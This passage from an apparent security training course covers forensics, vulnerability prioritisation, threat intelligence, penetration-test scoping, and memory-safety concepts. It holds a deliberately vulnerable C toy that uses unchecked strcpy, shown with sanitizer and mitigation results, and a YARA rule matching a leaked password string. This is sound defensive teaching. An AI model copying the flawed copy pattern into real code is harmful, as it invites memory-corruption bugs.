**Cloud.** Snapshots of disks, audit logs and flow logs replace physical imaging. Keep the snapshot in a separate project with restricted access, and remember that storage-level encryption keys are part of the evidence chain.

**Authorisation and privacy.** Examine only systems and accounts you are authorised to examine, and handle personal data found during an investigation on a need-to-know basis.

> **Interview:** "Why hash a disk image?" To prove integrity. The hash taken at acquisition is recorded in the chain of custody; later anyone can recompute it and any change to the image shows as a different value. Work on copies verified against that hash.

> **Interview:** "What is the order of volatility?" Collect the most short-lived evidence first: registers and cache, then memory and network state, then temporary files, disk, remote logs and finally archives. Powering off first would lose the most valuable and most fragile data.
:::

::: check
?? Why is memory captured before the disk?
Memory is volatile: running processes, network connections and keys vanish at power-off, while a disk image survives a shutdown. RFC 3227 orders collection from most to least volatile.

?? In the demo, what did the changed hash of `working.img` prove, and what did the unchanged check on `disk.img` prove?
It proved that changing a single byte produces a different SHA-256, so the copy no longer matched. The `disk.img: OK` result proved the original was untouched, so the analysis could be repeated from a pristine source.

?? Why is a timeline from one log source not enough?
Attackers can delete or alter one source, clocks can differ, and each source sees only part of the activity. Merged, normalised timelines reveal gaps and contradictions that point to more of the story.
:::

::: resources
- Spec: [RFC 3227: Guidelines for Evidence Collection and Archiving](https://www.rfc-editor.org/rfc/rfc3227) · the order of volatility and handling rules
- Docs: [NIST SP 800-86: Guide to Integrating Forensic Techniques into Incident Response](https://csrc.nist.gov/pubs/sp/800/86/final) · collection, examination, analysis and reporting
- Repo: [Volatility 3](https://github.com/volatilityfoundation/volatility3) · the open memory analysis framework
- Docs: [The Sleuth Kit and Autopsy](https://www.sleuthkit.org/) · open disk forensics tools
- Docs: [Plaso (log2timeline)](https://plaso.readthedocs.io/) · super-timeline generation from many sources
- Blog: [The DFIR Report](https://thedfirreport.com/) · real intrusions written up with timelines, a good way to see forensics applied
- Video: [Introduction to Memory Forensics (13Cubed)](https://www.youtube.com/watch?v=1PAGcPJFwbE) · what memory analysis shows
:::

### Vulnerability management: scanning, patching and prioritisation

::: plain
A building manager walks the corridors every month with a checklist: which doors have weak locks, which windows do not close, which fire exits are blocked. There are always more problems than repair budget, so the manager fixes first the door that faces the street and that burglars are known to be trying, not the one in the basement that only a very determined person could reach. Vulnerability management is that routine for software: find weaknesses on a schedule, rank them by real danger, fix them within agreed deadlines, and check the fix worked.
:::

**The loop.** (1) Know your **assets**: you cannot scan or patch what you do not know exists. (2) **Scan** on a schedule. (3) **Prioritise**. (4) **Remediate**: patch, reconfigure, or add a compensating control. (5) **Verify** with a rescan. (6) **Report** numbers that show whether you are getting better.

**Kinds of scanning.**

| Kind | What it looks at | Typical tools |
|---|---|---|
| Network scan | Listening services and their versions from outside | Nessus (commercial, Tenable), OpenVAS (the scanner in Greenbone's community edition), Qualys |
| Authenticated scan | Installed packages and settings, using a login | The same tools, with credentials |
| Agent-based | A small agent reports software and configuration | Vendor agents, cloud security tools |
| Container and dependency scan (SCA) | Libraries inside images and build files | Trivy, Grype, OWASP Dependency-Check, your registry's scanner |
| Cloud posture | Misconfigurations such as public buckets | Security Command Center, cloud security posture tools |

None of these is installed here, so I show no scanner output. The concepts carry over: an unauthenticated scan sees what a stranger sees and produces more false positives (it guesses from banners); an authenticated scan sees the truth about installed packages but needs credentials to be stored and protected. **Scan only what you own or have written permission to scan.** Scanners send traffic that can slow or crash fragile systems, and scanning other people's networks is illegal in many places.

**Reading a score.** A **CVE** id (for example CVE-2021-44228) names one vulnerability; NVD adds its record and scores. **CVSS** (Common Vulnerability Scoring System, from FIRST) rates **severity** from 0 to 10 using attributes such as attack vector, complexity, privileges required and impact. Version 3.1 is still very common in scanner output; version 4.0 (published in 2023) adds more detail and naming for base, threat and environmental scores. CVSS describes how bad a flaw could be in general, not how likely it is to be used against you. **EPSS** (Exploit Prediction Scoring System, also from FIRST) estimates the probability that a vulnerability will be exploited in the wild in the next 30 days, as a number between 0 and 1. The **KEV catalogue** from CISA lists vulnerabilities with evidence of active exploitation; US federal agencies must fix them by set deadlines under Binding Operational Directive 22-01, and everyone else can use the list as a strong signal.

To make the formula real, `prioritise.py` (run) implements the CVSS 3.1 base score and checks itself against vectors with well-known scores before using it:

```text
self-test against published scores:
  AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H -> 10.0 (expected 10.0)
  AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H -> 9.8 (expected 9.8)
  AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N -> 6.1 (expected 6.1)
  AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H -> 8.8 (expected 8.8)
```

The expected values are the ones the specification's formula gives and that NVD shows for these common vectors (9.8 for an unauthenticated network flaw with full impact, 6.1 for the classic reflected cross-site scripting vector). Then it ranks five made-up findings. The EPSS values and KEV flags below are **invented for the demo** (they belong to no real CVE); only the CVSS arithmetic is real:

```python
def priority(cvss, epss, kev, exposure, crit):
    if kev and exposure == "internet":            return "P0", "48 hours"
    if kev or (epss >= 0.2 and exposure == "internet"): return "P1", "7 days"
    if cvss >= 9 or (cvss >= 7 and crit == 3):    return "P2", "30 days"
    return "P3", "90 days"
# Output:
# Sorted by CVSS only:           VULN-A > VULN-E > VULN-B > VULN-D > VULN-C
# Sorted by the policy below:    VULN-C > VULN-E > VULN-A > VULN-D > VULN-B
#
# id      cvss  epss  kev   exposure  crit  prio  fix within
# VULN-C   6.1  0.91  True  internet    3  P0    48 hours
# VULN-E   9.8  0.30  False internet    2  P1    7 days
# VULN-A   9.8  0.02  False internal    1  P2    30 days
# VULN-D   7.8  0.01  False internal    3  P2    30 days
# VULN-B   8.8  0.04  False internal    2  P3    90 days
```

The scanner's sort puts `VULN-C` (CVSS 6.1) last, but it is on the KEV list, reachable from the internet and on a critical asset, so it goes first. Conversely `VULN-B` with a CVSS of 8.8 is internal, unlikely to be exploited and can wait. The thresholds and deadlines (48 hours, 7 days, 30 days, 90 days) are my example policy, not a standard: yours comes from your risk appetite, and regulators or contracts may set limits.

[[fig:secops_prio]]

**Patching well.** Patching is change management: test in staging, roll out in rings (a few hosts, then more), keep a rollback, and watch error rates. When you cannot patch quickly, use a **compensating control**: disable the vulnerable feature, restrict network access, or add a web application firewall (WAF) rule as a virtual patch. Record every exception with an owner and an expiry date, and review them; an exception without an end date is a permanent risk.

**Data platform angle.** Your Spark and Kafka clusters ship with hundreds of libraries. A software bill of materials (SBOM) lists them, so when the next Log4j-style flaw is announced you can answer "are we affected?" in minutes. Rebuild images regularly rather than patching running containers.

> **Pitfall:** Treating the scanner's severity as the priority. A "critical" on an isolated test box and a "medium" on an internet-facing login service are not equally urgent. Add exposure, exploitation evidence and asset value.

> **Tip:** Report three numbers monthly: coverage (share of assets scanned), age (how long criticals stay open), and SLA compliance (share fixed within the deadline). Improvement in those is visible and honest.

::: deeper
**False positives and negatives.** Banner-based detection reports a flaw even when the distribution back-ported the fix without changing the version string. Authenticated scans and vendor advisories resolve this. Scanners also miss custom code, so pair them with code review and testing.

**CVSS versions.** A score without a vector string is not enough, and a score without the version is ambiguous. CVSS 4.0 names the combinations: CVSS-B (base only), CVSS-BT (base plus threat), CVSS-BE (base plus environmental) and CVSS-BTE. Vendors and NVD publish base scores; you must add your own environment.

**SSVC.** The Stakeholder-Specific Vulnerability Categorization method from CISA and Carnegie Mellon's CERT/CC gives a decision tree (track, track*, attend, act) based on exploitation status, technical impact, automatability and mission impact, as an alternative to a single number.

**Remediation paths.** For libraries: update the dependency, or pin and backport a fix. For hosts: vendor patch, configuration change, or removal of the component. For code: fix and redeploy. Measure the time from disclosure to fix, and keep the reasoning for anything you defer.

> **Interview:** "CVSS vs EPSS?" CVSS measures the technical severity of a flaw assuming it is exploited; EPSS estimates how likely exploitation is in the next 30 days. Use CVSS for impact, EPSS and the KEV list for likelihood, and your own context (exposure, asset value) to decide.

> **Interview:** "You have 5,000 findings. Where do you start?" Filter to assets that are reachable from the internet or hold sensitive data; put known-exploited (KEV) and high-EPSS items first; then high CVSS on critical assets; fix whole classes with one change (base image, shared library); set SLAs by tier and report against them.
:::

::: check
?? Why is a CVSS base score not a risk score?
It measures the technical severity of a vulnerability in general. Risk also depends on how likely exploitation is, whether the system is exposed, what the asset is worth and what controls exist.

?? What does EPSS predict, and over what period?
The probability, from 0 to 1, that a vulnerability will be exploited in the wild within the next 30 days.

?? Name two compensating controls when a patch cannot be applied for weeks.
Disable or restrict the vulnerable feature or service (for example firewall it to a small set of addresses), or place a WAF or IPS rule in front as a virtual patch. Record an expiry and monitor for exploitation attempts.
:::

::: resources
- Docs: [FIRST EPSS](https://www.first.org/epss/) · the model, the data and the API
- Docs: [CISA Known Exploited Vulnerabilities catalogue](https://www.cisa.gov/known-exploited-vulnerabilities-catalog) · what attackers are actually using
- Docs: [CVSS v3.1 specification](https://www.first.org/cvss/v3.1/specification-document) · the formulas used in the script above
- Article: [CISA SSVC guide](https://www.cisa.gov/stakeholder-specific-vulnerability-categorization-ssvc) · a decision-tree alternative to scores
- Docs: [Greenbone community documentation](https://greenbone.github.io/docs/latest/) · set up OpenVAS-based scanning in a lab you own
- Video: [An Introduction to EPSS](https://www.youtube.com/watch?v=vw1RlZCSRcQ) · from FIRST, the team that maintains it
- Video: [CVE and CVSS explained](https://www.youtube.com/watch?v=oSyEGkX6sX0) · Red Hat Security Detail, short and clear
:::

### Threat intelligence and learning from public post-mortems

::: plain
Neighbourhood watch groups share notes: "a van with this number plate has been trying back doors on our street this week." You do not need to have been robbed to benefit; you can check your own doors. Threat intelligence is that sharing for the internet: lists of addresses, domains, file fingerprints and, more valuably, descriptions of how particular attackers work. The skill is in separating useful tips from rumours and stale news.
:::

**Levels of intelligence.** **Strategic** intelligence (who targets our industry and why) is for executives and planning. **Operational** intelligence (how a campaign works, what tools it uses) is for hunters and defenders. **Tactical** intelligence describes attacker techniques, usually as MITRE ATT&CK technique ids. **Technical** intelligence is the raw indicators.

**Indicators of compromise (IOCs).** An IOC is a fact that suggests a compromise: an IP address, a domain, a URL, a file hash, a registry key, a mutex name. David Bianco's **Pyramid of Pain** ranks them by how much it hurts an attacker when you block them. Hash values are trivial to change; addresses and domain names are easy; network and host artefacts are annoying; tools are harder; and **tactics, techniques and procedures (TTPs)** are the hardest to change. Indicators catch yesterday's attack cheaply; behavioural detections catch the next one.

**Using feeds without drowning.** Every indicator should carry a source, a confidence, a first-seen date and an **expiry**, because addresses get reused by innocent users and domains are taken down. `ioc.py` (run) does the basics on the synthetic data: it refangs indicators published in the safe "defanged" form (`203[.]0[.]113[.]50`, so that nobody clicks them by accident), drops the expired ones, matches the rest against events, and only alerts above a confidence threshold:

```text
skip expired: old-campaign[.]example
4 live indicators

c2[.]bad-domain[.]example    confidence= 95 matches=   1  -> alert
198[.]51[.]100[.]99          confidence= 90 matches=   2  -> alert
203[.]0[.]113[.]50           confidence= 80 matches=  41  -> alert
198[.]51[.]100[.]7           confidence= 20 matches=  65  -> enrich only (low confidence)
```

The last line is the lesson. The low-confidence address matched 65 events, and every one of them was an ordinary client in my generated traffic. Alerting on it would have buried the analysts. The threshold (70 here) is my choice for the demo.

**Sharing formats and platforms.** **STIX** is a structured language for describing indicators, malware, campaigns and their relationships; **TAXII** is a protocol to exchange STIX; **MISP** is an open-source platform that stores, correlates and shares intelligence; ISACs (information sharing and analysis centres) share within an industry. **YARA** rules describe patterns in files or memory, and a toy one looks like this (not run; YARA is not installed here):

```text
rule demo_config_leak
{
    strings:
        $a = "password=" ascii
        $b = "db.internal.example" ascii
    condition:
        all of them
}
```

**Learning from public post-mortems.** Breach reports and vendor incident write-ups are free education. Read them to see which controls would have stopped or shortened the incident in your own environment. For example, the 2019 Capital One breach is summarised by Krebs on Security (linked below) and explained in the video listed in the resources: a request-forgery weakness in a web application firewall setup, chained with an over-broad cloud role, exposed stored data. Whatever the details, the pattern it shows applies to you: a single flaw plus excess privilege equals a breach, so review both. Cloudflare and Google publish detailed technical post-mortems of outages and security incidents; the US Cyber Safety Review Board's report on the Log4j event shows the same idea at industry scale (search for its title).

**Reading a report critically.**

| Question | Why it matters |
|---|---|
| Who wrote it, and what do they gain? | Victims minimise, vendors advertise their product, attackers boast |
| What is evidence and what is assumption? | "Likely" and "appears" mark guesses; look for logs and artefacts |
| Root cause or trigger? | The phished user was the trigger; the missing MFA and flat network were the causes |
| What is missing? | Dwell time, scope and detection method are often left out |
| What would detect this on my systems? | Turn the story into a rule, a log source or a control |

> **Pitfall:** Blocking indicators in bulk without context. Shared addresses (cloud providers, VPNs, CDNs) belong to innocent customers too; an expired or wrong indicator can break business traffic.

> **Tip:** Turn each report into ATT&CK techniques and check your detection coverage with ATT&CK Navigator. It makes "learning from others" a measurable backlog.

::: deeper
**Confidence and the Admiralty system.** Intelligence shops grade source reliability and information credibility separately (letters and numbers in the Admiralty system), because a reliable source can report something unverified. Mirror that by recording both.

**Threat hunting.** Hunting starts from a hypothesis, for example "an attacker with a stolen cloud key would list buckets from a new address", and searches logs for evidence before an alert exists. Good hunts end as new detection rules.

**Attribution.** Naming the actor behind an attack is difficult and rarely needed for defence. Spend effort on what they did (techniques) instead of who they are, and be wary of confident attribution in vendor reports.

**Privacy and law.** Intelligence may contain personal data (email addresses, victim names). Follow sharing agreements, such as the Traffic Light Protocol (TLP) labels that mark how far a report may be passed on.

> **Interview:** "What is the Pyramid of Pain?" A model that ranks indicator types by the cost to the attacker of changing them: hashes, IP addresses, domains, network and host artefacts, tools, TTPs. Detections high on the pyramid force the attacker to change behaviour, which is costly, whereas hash or address blocks are trivially evaded.

> **Interview:** "How would you use a threat feed?" Ingest with source, confidence and expiry; match against DNS, proxy and flow logs; alert only for high-confidence hits, enrich the rest; measure false positives per feed and drop the noisy ones; and prefer behavioural detections for known techniques.
:::

::: check
?? Why defang indicators when sharing them?
Writing `hxxp` and `[.]` stops email clients and chat tools turning them into clickable links, so nobody opens a malicious address by accident. Tools refang them before matching.

?? In the demo, why was the address with 65 matches only enriched and not alerted?
Its confidence was 20, below the threshold, and the matches were ordinary client traffic. Alerting on low-confidence indicators creates false positives.

?? Name three questions to ask when reading a breach report.
Who wrote it and what do they gain; what is evidence versus assumption; what was the root cause rather than the trigger; what is missing; and which of my controls would catch this.
:::

::: resources
- Repo: [MITRE ATT&CK](https://attack.mitre.org/) · techniques, groups and software, free
- Blog: [The Pyramid of Pain (David Bianco)](https://detect-respond.blogspot.com/2013/03/the-pyramid-of-pain.html) · the original post
- Docs: [MISP project](https://www.misp-project.org/) · an open-source threat intelligence sharing platform
- Blog: [The DFIR Report](https://thedfirreport.com/) · detailed public intrusion write-ups with timelines and detections
- Blog: [Krebs on Security: Capital One data theft impacts 106M people](https://krebsonsecurity.com/2019/07/capital-one-data-theft-impacts-106m-people/) · a post-mortem worth reading critically
- Video: [The Firewall Was the Way In: The Capital One Hack](https://www.youtube.com/watch?v=E_-pSuju-7Q) · how request forgery and a broad role chained together
- Video: [The Pyramid of Pain Explained (TryHackMe, Motasem Hamdan)](https://www.youtube.com/watch?v=34oI1ayc8rU) · a walkthrough of the model with examples
:::

## Offence for defenders, and practice

To defend well you need to understand how attackers work, and the only legitimate way to learn it is within clear limits: your own machines, intentionally vulnerable practice targets, and engagements where the owner has agreed in writing. This group covers how professional testing is scoped and reported, why certain classes of bug (memory-safety bugs) keep causing breaches, and how organisations organise attack and defence teams to make each other better.

The second half is about you. Where to practise for free, how bug bounty programmes work and how to take part safely, and how to plan a year of study and certifications. Everything here stays defensive and conceptual: there is no malware and no exploit for a real product, and every demonstration runs against a program I wrote or a service I own.

### Penetration testing methodology: scope, rules of engagement and reporting

::: plain
Imagine hiring a locksmith to test your shop's security. You would sign a paper that says which doors they may try, at what hours, which ones they must leave alone (the safe with the customers' valuables), and who to call if they get stuck. At the end you expect a written report: what they opened, how, and how to fix it. A penetration test is exactly that, for computer systems. The paper and the report are as important as the lock-picking.
:::

**What a penetration test is.** A **penetration test** (pentest) is an authorised, time-boxed attempt to find and demonstrate weaknesses in a defined set of systems, followed by a report. It differs from a vulnerability scan, which lists possible weaknesses automatically, because a tester validates findings, chains them together and shows real impact. A **vulnerability assessment** sits between the two. A **red team** engagement (later topic) is broader: it tests detection and response over weeks with a goal such as "reach the customer database".

**Authorisation comes first.** Unauthorised access to computer systems is a crime in most countries (for example under the UK Computer Misuse Act 1990 and the US Computer Fraud and Abuse Act). A test needs a signed agreement from someone with the authority to grant it, often called the authorisation letter. Testing a third party (your cloud provider, a SaaS vendor, a hosting company) needs their permission too: each cloud provider publishes a penetration testing policy, and you must read it before touching anything (the Google Cloud and AWS pages are linked below).

**Scope and rules of engagement (RoE).** The RoE document states:

- **In scope:** exact addresses, domains, applications and environments, and which are off limits (production payment systems, third-party services).
- **Permitted techniques and forbidden ones:** for example no denial of service, no social engineering of staff, no physical entry, no data exfiltration beyond proof.
- **Timing:** dates and hours, with the client's on-call contacts.
- **Handling of data:** how test data and any sensitive information found are stored and destroyed.
- **Stop conditions and emergency contacts:** what to do if the tester finds a live criminal intrusion or causes an outage.
- **Knowledge level:** **black box** (no information), **grey box** (some accounts and documents), **white box** (source code and architecture).

A small toy, `scope_guard.py` (run), shows why scope is enforceable data. The ranges are documentation addresses, and the rules are my example:

```python
ROE = {"in_scope": ["192.0.2.0/25", "198.51.100.0/28"], "out_of_scope": ["192.0.2.10/32"],
       "window": ("2026-01-05T09:00", "2026-01-09T18:00"), "forbidden": {"dos", "phishing-staff", "physical"}}
# Output:
# 192.0.2.50    port-scan  2026-01-06T10:00  ALLOW  ok
# 192.0.2.10    port-scan  2026-01-06T10:00  BLOCK  explicitly out of scope
# 192.0.2.200   port-scan  2026-01-06T10:00  BLOCK  not in the scope list
# 198.51.100.5  dos        2026-01-06T10:00  BLOCK  action 'dos' is forbidden by the RoE
# 198.51.100.5  web-test   2026-01-12T10:00  BLOCK  outside the agreed test window
```

Real teams put a check like this in front of their tooling, so that a mistyped address cannot turn a test into an incident. Note that an address in the same block as in-scope hosts (`192.0.2.10` sits inside `192.0.2.0/25`) can still be out of scope: the exclusion is checked first.

**Methodologies.** You do not invent a process. The common ones are:

| Framework | What it gives you |
|---|---|
| **PTES** (Penetration Testing Execution Standard) | Seven stages: pre-engagement, intelligence gathering, threat modelling, vulnerability analysis, exploitation, post-exploitation, reporting |
| **NIST SP 800-115** | A government technical guide: planning, discovery, attack, reporting |
| **OWASP Web Security Testing Guide (WSTG)** | A test catalogue for web apps and APIs: information gathering, configuration, identity, authentication, authorisation, sessions, input validation, error handling, cryptography, business logic, client-side |
| **OWASP ASVS** | Verification requirements you can test against |
| **MITRE ATT&CK** | A technique catalogue for planning adversary-style tests |

The PTES site did not respond when I checked it while writing this section, so I did not link it; search for it by name and compare with the NIST and OWASP documents.

**The shape of an engagement.** Kick-off and RoE sign-off; reconnaissance and mapping the attack surface; vulnerability identification (tools plus manual work); controlled validation of findings, stopping at proof (read a harmless marker, do not download customer data); post-exploitation only as far as the RoE allows; reporting; a debrief; and a **retest** to confirm fixes. Tools you will hear about (not run here, and only for systems you own or may test): Nmap for discovery, Burp Suite and OWASP ZAP for web testing, Metasploit as a framework. Tools do not make a tester; method and judgement do.

**A good report.** The report is the product. It needs:

1. An **executive summary** in plain language: overall risk, the few things that matter most and what to do first.
2. **Scope and method:** what was tested, when, from where, with what limits.
3. **Findings**, each with a title, severity (with the scoring method and your reasoning), affected asset, description, **evidence** (requests, responses, screenshots), **reproduction steps** another person can follow, the business **impact**, and a concrete **recommendation**.
4. **Positive observations** (what worked) and a list of what was not tested.
5. An appendix with raw details.

Rate severity with CVSS plus context, and say so. Avoid scare words and avoid padding the report with scanner output: a 200-page dump hides the three findings that matter.

> **Pitfall:** Going "a little outside" scope because it looks interesting. An address next to yours in the same cloud account is not yours. Stop, note it, ask.

> **Tip:** Keep a timestamped log of every action (target, command, result) during the test. It protects you if something breaks, and it feeds the report.

::: deeper
**Testing in production.** Many tests run against production, so agree on rate limits, on-call contacts and a "pause" word. Avoid actions that lock accounts or fill queues without warning.

**Social engineering and physical tests.** They need separate, explicit authorisation and careful handling of staff, including how to protect the people who fall for them: report the process, not names, unless policy says otherwise.

**Cloud testing.** You test your own projects or accounts within the provider's policy; you do not test the provider's infrastructure. Google Cloud, for instance, publishes that customers may test their own projects subject to its policies, and AWS lists permitted services: read the current pages.

**Bug bounty versus pentest.** A pentest is scoped, paid and time-boxed with a known team; a bounty is open-ended and pays per valid finding. Mature teams use both.

**Purple and continuous testing.** Continuous automated validation and regular purple exercises (next topics) complement the annual pentest.

> **Interview:** "What must be in place before a penetration test starts?" Written authorisation from someone who owns the systems, a defined scope with exclusions, rules of engagement (techniques, timing, data handling, contacts), and agreement on reporting and retest. For third-party systems, their consent too.

> **Interview:** "What is the difference between a vulnerability scan and a pentest?" A scan is automated detection of known weaknesses with many false positives. A pentest adds human validation, chaining of findings, and a demonstration of impact within an agreed scope, ending in a report with remediation advice.
:::

::: check
?? Who must authorise a penetration test, and in what form?
A person with authority over the systems (and over any third-party systems involved), in writing, with the scope and rules of engagement attached.

?? What is the difference between black box, grey box and white box testing?
Black box gives the tester no inside information; grey box gives some accounts or documents; white box gives source code and architecture. More knowledge finds more issues in the same time but mimics a less informed attacker.

?? Why does a finding need reproduction steps?
So the client's engineers can confirm the issue, fix it and later check the fix without the tester present.
:::

::: resources
- Docs: [NIST SP 800-115: Technical Guide to Information Security Testing and Assessment](https://csrc.nist.gov/pubs/sp/800/115/final) · planning, discovery, attack and reporting
- Docs: [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/) · the test catalogue for web applications and APIs
- Docs: [Google Cloud: penetration testing policy](https://support.google.com/cloud/answer/6262505) · what customers may test
- Docs: [AWS penetration testing policy](https://aws.amazon.com/security/penetration-testing/) · permitted services and prohibited activities
- Blog: [PortSwigger Research](https://portswigger.net/research) · articles from a web testing vendor on new attack techniques and defences
- Video: [Ethical Hacking Legal Boundaries and Rules of Engagement](https://www.youtube.com/watch?v=rwuQfIOBU5E) · authorisation and scope in plain language
- Video: [How To Write A Penetration Testing Report (HackerSploit)](https://www.youtube.com/watch?v=J34DnrX7dTo) · structure and examples
:::

### Exploitation concepts without the weapons: buffer overflows, ROP and memory safety

::: plain
A parking garage has numbered bays. A careless attendant who ignores the numbers and parks a long truck across three bays crushes the cars in the next two. A **buffer overflow** is a program writing more data into a fixed-size space than it can hold, so the surplus spills over into whatever is stored next to it. If the neighbour happens to hold something the program trusts, an attacker who controls the surplus can steer the program. Some languages put a guard on every bay. Others (C and C++) leave the checking to the programmer.
:::

**Why it happens.** A program keeps local variables on the **stack**: a block of memory per function call, next to bookkeeping such as the address to return to when the function ends. Dynamically allocated data lives on the **heap**. In C, an array does not know its own length, and functions such as `strcpy` copy until they find a zero byte, whatever the destination size. If the data is longer than the destination, the write continues into adjacent memory. That is **memory corruption**. Variants include overflows on the heap, reading past the end of a buffer (as in the 2014 Heartbleed bug in OpenSSL), **use-after-free** (using memory after it has been released), double free, format-string bugs, and integer overflows that make a size calculation too small.

**A toy program you can run.** The program below is deliberately flawed and is mine. It copies an argument into an 8-byte buffer without checking length. I ran it on the Mac (Apple clang, arm64) in several ways; this is a lab on my own toy, and the only goal is to see the bug and the defences:

```c
#include <stdio.h>
#include <string.h>

/* A deliberately flawed toy: strcpy trusts the input length. */
static void greet(const char *name) {
    char buf[8];
    strcpy(buf, name);              /* BUG: no length check */
    printf("hello, %s\n", buf);
}

int main(int argc, char **argv) {
    greet(argc > 1 ? argv[1] : "bob");
    return 0;
}
```

Compiled with **AddressSanitizer** (`clang -g -fsanitize=address -o toy_asan toy.c`), a short name works and a long one is stopped with a precise report (the addresses vary between runs; I trimmed the report to its key lines):

```text
$ ./toy_asan bob
hello, bob
$ ./toy_asan AAAAAAAAAAAAAAAAAAAA
==53523==ERROR: AddressSanitizer: stack-buffer-overflow on address 0x00016fafa828 at pc 0x000100b9aaf4 bp 0x00016fafa7f0 sp 0x00016faf9fa0
WRITE of size 21 at 0x00016fafa828 thread T0
    #1 0x0001003049c8 in greet toy.c:7
    #2 0x000100304898 in main toy.c:12
    [32, 40) 'buf' (line 6) <== Memory access at offset 40 overflows this variable
SUMMARY: AddressSanitizer: stack-buffer-overflow toy.c:7 in greet
```

It names the type of bug, the size (21 bytes: 20 letters and the terminating zero), the line of code and the variable that was overrun. ASan is a **development and testing** tool: it slows programs and is not for production, but it turns silent corruption into a clear failure.

Now the same bug built in different ways, run with names of 11 and 32 characters. The table shows the process exit status (`$?` in the shell): 0 is normal, and 128 plus a signal number means the process was killed (133 is SIGTRAP, 134 is SIGABRT, 138 is SIGBUS on macOS).

| Build | 11 characters | 32 characters | What happened |
|---|---|---|---|
| Default Apple clang | 133 | 133 | The compiler's checked copy (`_FORTIFY_SOURCE`, which swaps `strcpy` for a size-checking version) stopped the copy |
| `-D_FORTIFY_SOURCE=0` (default stack protector on) | 134 | 134 | A **stack canary** (a secret value placed before the return address) was found changed when the function returned, and the program aborted |
| `-fno-stack-protector` (fortify on) | 133 | 133 | Again the checked copy stopped it |
| Both off | 0 | 138 | 11 characters: **silent corruption**, the program carried on; 32 characters: a crash |
| `-fsanitize=address` | 134 | 134 | ASan report, as above |
| Fixed with `snprintf(buf, sizeof buf, "%s", name)` | 0 | 0 | The copy was truncated safely; no bug |

The row to remember is "both off, 11 characters": exit status 0. The bug had happened, and nothing said so. That is why memory-safety bugs hide for years, and why attackers value them.

**Modern mitigations.** Each makes exploitation harder and none fixes the bug:

- **Stack canaries** detect a stack overwrite before the function returns.
- **NX / DEP** (no-execute, data execution prevention) marks data pages non-executable, so injected bytes cannot simply be run.
- **ASLR** (address space layout randomisation) and **PIE** (position-independent executables) randomise where code and data load, so an attacker cannot know addresses in advance.
- **Fortified libraries and bounds-checked containers** catch common misuse at run time.
- **Control-flow integrity** and hardware features (pointer authentication and memory tagging on recent Arm chips) check that jumps go where the program intended.

**Return-oriented programming (ROP), conceptually.** Once data pages cannot be executed, an attacker who can corrupt the return address can still make the program "run" by chaining small snippets of code that already exist in the program and its libraries, each ending in a return. The existing code does the work; only the order is attacker-chosen. It is a response to NX, and it is why randomising addresses (ASLR), canaries and control-flow integrity matter together. I do not build such a chain here: you do not need one to understand the defensive point, which is that "the data cannot be executed" does not make a memory bug safe.

**Memory-safe languages.** Java, C#, Go, Python, JavaScript and Rust check array bounds and manage memory in ways that rule out the classic overflow. Rust does so without a garbage collector by using **ownership and borrowing** rules that the compiler enforces (a value has one owner; references cannot outlive it), catching use-after-free at compile time. Microsoft and the Chromium project (its memory-safety page is easy to find) have each published analyses that found memory-safety errors to be the largest single class of their serious security bugs, and government agencies including CISA now recommend memory-safe languages for new projects (the Microsoft post and the CISA guidance are linked below; read the current figures there). The practical advice: write new network-facing parsers in a memory-safe language; when you must keep C or C++, compile with warnings and hardening flags, run tests under sanitizers, and fuzz the code that parses untrusted input. Note that `unsafe` Rust and foreign-function calls bring some risk back, and logic bugs remain in every language.

> **Pitfall:** Believing that mitigations mean the bug does not matter. Mitigations raise the cost of exploitation; a memory bug that can corrupt data can still crash a service (a denial of service) or leak secrets.

> **Tip:** Run your own tests under AddressSanitizer in continuous integration for any native code. The extra runtime is cheap compared with a CVE.

::: deeper
**Reading past the end.** Heartbleed was a missing bounds check on a length field supplied by the peer: the server copied more bytes from its memory than the request contained. No code was injected; secrets simply leaked. It shows that memory bugs include information disclosure as well as control of execution.

**Where this matters for a data engineer.** The Python, Java and Scala you write are memory-safe, but the engines beneath them (parsers, compression, codecs, JNI and native extensions such as image and XML libraries) often are not. Keep native dependencies updated and be wary of parsing untrusted files with them.

**Fuzzing.** A **fuzzer** feeds a program large numbers of mutated inputs and watches for crashes; with a sanitizer attached it finds overflows automatically. Tools such as libFuzzer and AFL++ are standard. Fuzz only software you own or have permission to test.

**Exploit development as a career.** It exists (vulnerability research, red teams), and free training that uses sandboxed challenges is available (see the practice topic). Stay within the rules of the platform.

> **Interview:** "What is a buffer overflow and how do you prevent it?" Writing more data than a buffer holds, corrupting adjacent memory. Prevent it by using memory-safe languages or bounds-checked APIs (`snprintf` rather than `strcpy`), validating lengths, enabling compiler and OS mitigations (canaries, NX, ASLR, fortify), testing under sanitizers and fuzzing parsers.

> **Interview:** "Why does ASLR not make a buffer overflow harmless?" It only hides addresses. The overflow still corrupts memory, which can crash the program, leak data or, combined with an information leak that reveals addresses, still be exploited. It is a mitigation, not a fix.
:::

::: check
?? In the table, what does exit status 0 for "both off, 11 characters" tell you?
The program overflowed its buffer and carried on without any visible error: silent memory corruption, the reason such bugs go unnoticed.

?? What does a stack canary do?
It places a value between local buffers and the saved return address, and checks it before returning. If an overflow has changed it, the program aborts instead of jumping to a corrupted address.

?? Why do memory-safe languages help, and what do they not cover?
They check bounds and manage lifetimes, ruling out classic overflows and use-after-free in safe code. They do not cover logic flaws, injection or unsafe sections and native libraries they call.
:::

::: resources
- Docs: [AddressSanitizer (Clang documentation)](https://clang.llvm.org/docs/AddressSanitizer.html) · what it detects and how to use it on your own code
- Article: [We need a safer systems programming language (Microsoft Security Response Center)](https://msrc.microsoft.com/blog/2019/07/we-need-a-safer-systems-programming-language/) · the case, with data from Microsoft
- Article: [CISA: Memory Safe Languages, reducing vulnerabilities](https://www.cisa.gov/resources-tools/resources/memory-safe-languages-reducing-vulnerabilities-modern-software-development) · government guidance on moving to memory-safe languages
- Docs: [The Rust Book: understanding ownership](https://doc.rust-lang.org/book/ch04-00-understanding-ownership.html) · how Rust gets safety without a garbage collector
- Course: [UC Berkeley CS 161: Computer Security](https://cs161.org/) · free lecture notes on memory safety and defences
- Video: [Running a Buffer Overflow Attack (Computerphile)](https://www.youtube.com/watch?v=1S0aBV-Waeo) · a classic demonstration on a practice program
